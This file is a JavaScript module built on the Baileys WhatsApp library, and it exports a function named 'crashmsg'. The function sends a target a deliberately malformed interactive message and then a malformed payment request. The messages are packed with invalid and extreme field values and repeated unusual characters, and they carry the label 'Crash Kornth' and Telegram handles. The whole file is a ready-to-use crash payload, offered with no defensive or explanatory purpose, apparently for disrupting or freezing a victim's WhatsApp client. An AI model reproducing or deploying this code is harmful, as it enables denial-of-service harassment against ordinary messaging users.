'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const crypto = require('crypto');

async function crashmsg(foxspam, target) {
    try {
        const interactivePayload = {
            interactiveMessage: {
                header: {
                    hasMediaAttachment: true,
                    jpegThumbnail: null
                },
                contextInfo: {
                    participant: "0@s.whatsapp.net",
                    remoteJid: "status@broadcast",
                    conversionSource: "porn",
                    conversionData: crypto.randomBytes(16),
                    conversionDelaySeconds: 9999,
                    forwardingScore: 999999,
                    isForwarded: true,
                    quotedAd: {
                        advertiserName: "Kornth",
                        mediaType: "IMAGE",
                        jpegThumbnail: null,
                        caption: "Telegram@AGGS9 null 🦠"
                    },
                    placeholderKey: {
                        remoteJid: "0@s.whatsapp.net",
                        fromMe: false,
                        id: "ABCDEF1234567890"
                    },
                    expiration: -99999,
                    ephemeralSettingTimestamp: Date.now(),
                    ephemeralSharedSecret: crypto.randomBytes(16),
                    entryPointConversionSource: "WhatsaApp",
                    entryPointConversionApp: "WhatsApp",
                    actionLink: {
                        url: "t.me/Kornth_i",
                        buttonTitle: "action_button"
                    },
                    disappearingMode: {
                        initiator: 1,
                        trigger: 2,
                        initiatorDeviceJid: target,
                        initiatedByMe: true
                    },
                    groupSubject: "Telegram@AGGS9 🦠",
                    parentGroupJid: "0@g.us",
                    trustBannerType: "X",
                    trustBannerAction: 99999,
                    isSampled: true,
                    externalAdReply: {
                        title: "Telegram@AGGS9 🦠",
                        mediaType: 2,
                        renderLargerThumbnail: false,
                        showAdAttribution: false,
                        containsAutoReply: false,
                        body: "Ai Kornth ",
                        thumbnail: null,
                        sourceUrl: "t.me/Kornth_i",
                        sourceId: "9T7A4M1A",
                        ctwaClid: "ctwaClid",
                        ref: "ref",
                        clickToWhatsappCall: true,
                        ctaPayload: "ctaPayload",
                        disableNudge: true,
                        originalImageUrl: null
                    },
                    featureEligibilities: {
                        cannotBeReactedTo: true,
                        cannotBeRanked: true,
                        canRequestFeedback: true
                    },
                    forwardedNewsletterMessageInfo: {
                        newsletterJid: "0@newsletter",
                        serverMessageId: 1,
                        newsletterName: `Crash Kornth ~ ${"ꥈꥈꥈꥈꥈꥈ".repeat(10)}`,
                        contentType: 3,
                        accessibilityText: "Telegram@AGGS9 🦠"
                    },
                    statusAttributionType: 2,
                    utm: {
                        utmSource: "XsSource",
                        utmCampaign: "XsCampaign"
                    }
                },
                body: {
                    text: "Telegram@AGGS9 🦠"
                },
                nativeFlowMessage: {
                    buttons: [{
                        name: "payment_method",
                        buttonParamsJson: `{}`
                    }]
                }
            }
        };

        const msg1 = generateWAMessageFromContent(target, interactivePayload, {});
        await foxspam.relayMessage(target, msg1.message, { messageId: msg1.key.id });

        const paymentPayload = {
            requestPaymentMessage: {
                currencyCodeIso4217: 'USD',
                requestFrom: target,
                expiryTimestamp: null,
                contextInfo: {
                    remoteJid: " S ",
                    isForwarded: true,
                    forwardingScore: 979,
                    externalAdReply: {
                        title: " ⁖Telegram@AGGS9 system 🦠",
                        body: "Telegram@AGGS9 🦠",
                        mediaType: "VIDEO",
                        renderLargerThumbnail: true,
                        previewType: "VIDEO",
                        sourceUrl: "https://t.me/AGGS9",
                        mediaUrl: "https://t.me/AGGS9",
                        showAdAttribution: true,
                    }
                }
            }
        };

        await foxspam.relayMessage(target, paymentPayload, {
            participant: { jid: target },
            quoted: null,
            userJid: null,
            messageId: null
        });
        
    } catch (err) {
        console.error("Error", err);
    }
}

module.exports = { crashmsg: crashmsg };
